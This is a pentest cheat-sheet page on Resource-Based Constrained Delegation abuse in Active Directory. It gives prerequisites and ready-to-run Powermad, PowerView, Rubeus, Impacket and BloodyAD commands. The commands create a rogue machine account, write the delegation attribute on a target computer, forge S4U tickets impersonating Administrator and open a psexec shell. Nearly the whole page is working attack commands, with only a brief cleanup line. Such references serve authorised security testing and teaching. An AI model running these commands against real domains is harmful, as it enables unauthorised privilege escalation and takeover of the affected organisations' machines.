# Resource-Based Constrained Delegation (RBCD)

In RBCD, the **target** computer object controls who can delegate to it via `msDS-AllowedToActOnBehalfOfOtherIdentity`. If you have `GenericWrite` or `GenericAll` over a computer object, you can point its RBCD attribute to a machine account you control, then run S4U to impersonate `Administrator` on that computer.

---

## Prerequisites
1. `GenericWrite`, `GenericAll`, or `WriteProperty` on the **target** computer's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute.
2. A controlled account **with an SPN** (typically a machine account created via `ms-DS-MachineAccountQuota > 0`, or an already compromised computer/service account).
3. Impersonated user (`Administrator`) is **not** in `Protected Users` or `NOT_DELEGATED`.

---

## Exploitation

{% tabs %}
{% tab title="Windows (Powermad + PowerView + Rubeus)" %}
```powershell
# 1. Create a machine account (if MAQ > 0)
. C:\AD\Tools\Powermad.ps1
$pass = ConvertTo-SecureString 'P@ss123!' -AsPlainText -Force
New-MachineAccount -MachineAccount 'FakePC' -Password $pass

# 2. Build security descriptor for FakePC$ and write to target computer
$sid = Get-DomainComputer -Identity 'FakePC' -Properties objectsid | Select-Object -ExpandProperty objectsid
$sd = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$sid)"
$bytes = New-Object byte[] ($sd.BinaryLength)
$sd.GetBinaryForm($bytes, 0)
Set-DomainObject -Identity '<TARGET_COMPUTER>' -Set @{'msds-allowedtoactonbehalfofotheridentity'=$bytes}
```
```cmd
:: 3. Run S4U as FakePC$ impersonating Administrator
Rubeus.exe s4u /user:FakePC$ /password:"P@ss123!" /impersonateuser:Administrator /msdsspn:cifs/<TARGET> /ptt
```
{% endtab %}
{% tab title="Linux (Impacket / BloodyAD)" %}
```bash
# 1. Create machine account
impacket-addcomputer -computer-name 'FakePC$' -computer-pass 'P@ss123!' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASSWORD>'

# 2. Write RBCD attribute (BloodyAD or impacket-rbcd)
bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP> add rbcd '<TARGET_COMPUTER>$' 'FakePC$'
# OR:
impacket-rbcd <DOMAIN>/<USER>:'<PASSWORD>' -delegate-to '<TARGET_COMPUTER>$' -delegate-from 'FakePC$' -dc-ip <DC_IP> -action write

# 3. Request S4U service ticket & authenticate
impacket-getST -spn cifs/<TARGET> -impersonate Administrator -dc-ip <DC_IP> <DOMAIN>/'FakePC$':'P@ss123!'
export KRB5CCNAME=Administrator@cifs_<TARGET>@<DOMAIN>.ccache
impacket-psexec <DOMAIN>/Administrator@<TARGET> -k -no-pass
```
{% endtab %}
{% endtabs %}

**Cleanup:** Remove the attribute after testing (`impacket-rbcd ... -action flush` or `bloodyAD ... remove rbcd`).

